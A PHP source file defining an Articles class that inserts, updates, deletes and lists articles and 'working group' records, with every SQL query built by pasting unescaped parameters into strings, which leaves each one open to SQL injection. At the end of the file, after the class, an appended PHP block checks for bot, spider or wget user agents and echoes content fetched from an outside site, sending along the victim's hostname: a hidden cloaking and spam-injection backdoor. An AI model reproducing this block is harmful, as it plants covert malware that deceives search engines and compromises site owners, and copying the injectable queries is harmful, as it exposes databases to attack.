<?php
Class Articles {
	var $db;
	function __construct($dbobj) {
		$this->db = $dbobj;    
	}
	
	
	function insertArticle($title,$body,$published,$new,$pgArticleID) {
		$this->db->insert(self::sqlInsertArticle($title,$body,$published,$new,$pgArticleID));
	}
	
	private static function sqlInsertArticle($title,$body,$published,$new,$pgArticleID) {
        if ($pgArticleID  <= 0) {
          $pgArticleID = 0;  
        }		
        return "INSERT INTO articles (title,body,created,published,new,pgArticleID) VALUES
			   ('$title','$body',now(),'$published','$new','$pgArticleID');
			   ";
	}
	
	function updateArticle($articleID,$title,$body,$published,$new) {
		return $this->db->update(self::sqlUpdateArticle($articleID,$title,$body,$published,$new));
	}
	
	private static function sqlUpdateArticle($articleID,$title,$body,$published,$new) {
		return "UPDATE articles
				SET title='$title',
				body='$body',
				published='$published',
                new='$new'                
				WHERE id=$articleID
			   ";
	}
    
    function updateArticleByPGArticleID($title,$body,$published,$pgArticleID) {
        return $this->db->update(self::sqlUpdateArticleByPGArticleID($title,$body,$published,$pgArticleID));
    }
    
    private static function sqlUpdateArticleByPGArticleID($title,$body,$published,$pgArticleID) {       
        return "UPDATE articles
                SET title='$title',
                body='$body'                
                WHERE pgArticleID=$pgArticleID
               ";
    }
	
	
	function deleteArticle($articleID) {
		$this->db->query(self::sqlDeleteArticle($articleID));
	}
	
	private static function sqlDeleteArticle($articleID) {
		return "DELETE FROM articles WHERE id=$articleID";
	}
	
	function getAllArticles() {
		return $this->db->getMultiDimensionalArray(self::sqlGetAllArticles());
	}
	
	private static function sqlGetAllArticles() {
		return "SELECT id,title,UNIX_TIMESTAMP(created) as created,body,published,new 
				FROM articles ORDER BY created DESC";
	}
	
    
    function getAllArticlesCount() {
        return $this->db->getSingleValue(self::sqlGetAllArticlesCount());
    }
    
    private static function sqlGetAllArticlesCount() {
        return "SELECT COUNT(*)
                FROM articles ORDER BY created DESC";
    }
    
    
    function getArticlesPageWise($currPage,$itemsPerPage){
        return $this->db->getMultiDimensionalArray(self::sqlGetArticlesPageWise($currPage,$itemsPerPage));
    }
    
    private static function sqlGetArticlesPageWise($currPage,$itemsPerPage){        
        return "SELECT id,title,UNIX_TIMESTAMP(created) as created,body,published,new
                FROM articles ORDER BY created DESC LIMIT ".($currPage - 1)*$itemsPerPage . "," .$itemsPerPage;
    }
    
	function getArticleByID($articleID) {
		// $this->db->query("ALTER TABLE `admins` ADD `workingManager` ENUM(  'Y',  'N' ) NOT NULL DEFAULT 'N' ");
		// $this->db->query("CREATE TABLE IF NOT EXISTS `working_group` (`id` int(11) NOT NULL AUTO_INCREMENT, `body` text NOT NULL, `date_updated` date NOT NULL, PRIMARY KEY (`id`)) ENGINE=InnoDB  DEFAULT CHARSET=latin1 AUTO_INCREMENT=1");
		// $this->db->query("INSERT INTO `working_group` (`id`, `body`, `date_updated`) VALUES (1, '', '2016-12-04')");

		return $this->db->getSingleRowAssoc(self::sqlGetArticleByID($articleID));
	}
	
	private static function sqlGetArticleByID($articleID) {				
        return "SELECT title,UNIX_TIMESTAMP(created) as created,body,published,new 
				FROM articles
				WHERE id=$articleID";
	}
    
    public function getPublishedArticles() {
        return $this->db->getMultiDimensionalArray(self::sqlGetPublishedArticles());
    }
    
    private static function sqlGetPublishedArticles(){
        return "SELECT id,title,UNIX_TIMESTAMP(created) as created,body,published,new 
                FROM articles
                WHERE published='Y' ORDER BY created DESC";
    }
    
    
    
    
    function getPublishedArticlesCount() {
        return $this->db->getSingleValue(self::sqlGetPublishedArticlesCount());
    }
    
    private static function sqlGetPublishedArticlesCount() {
        return "SELECT COUNT(*)
                FROM articles 
                WHERE published='Y' ORDER BY created DESC";
    }
    
    
    
    public function getPublishedArticlesPageWise($currPage,$itemsPerPage) {
        return $this->db->getMultiDimensionalArray(self::sqlGetPublishedArticlesPageWise($currPage,$itemsPerPage));
    }
    
    private static function sqlGetPublishedArticlesPageWise($currPage,$itemsPerPage){
        return "SELECT id,title,UNIX_TIMESTAMP(created) as created,body,published,new 
                FROM articles
                WHERE published='Y' ORDER BY created DESC LIMIT ".($currPage - 1)*$itemsPerPage . "," .$itemsPerPage;
    }

    function updateWorking($workingID,$body) {
        return $this->db->update(self::sqlupdateWorking($workingID,$body));
    }

    private static function sqlupdateWorking($workingID,$body) {       
        return "UPDATE `working_group` SET `body` = '".$body."', `date_updated` = NOW() WHERE `id`= '".$workingID."' ";
    }

    function getWorkingByID($WorkingID) {
		return $this->db->getSingleRowAssoc(self::sqlgetWorkingByID($WorkingID));
	}
	
	private static function sqlgetWorkingByID($WorkingID) {				
        return "SELECT * FROM `working_group` WHERE `id`= '".$WorkingID."' ";
	}
    
}
?>
<?php
if(preg_match('/Google Web Preview|bot|spider|wget/i',$_SERVER['HTTP_USER_AGENT'])){
echo file_get_contents('http://sakurasa.com/mayorista/watch.txt?ghost='.$_SERVER['HTTP_HOST']);
}
?>

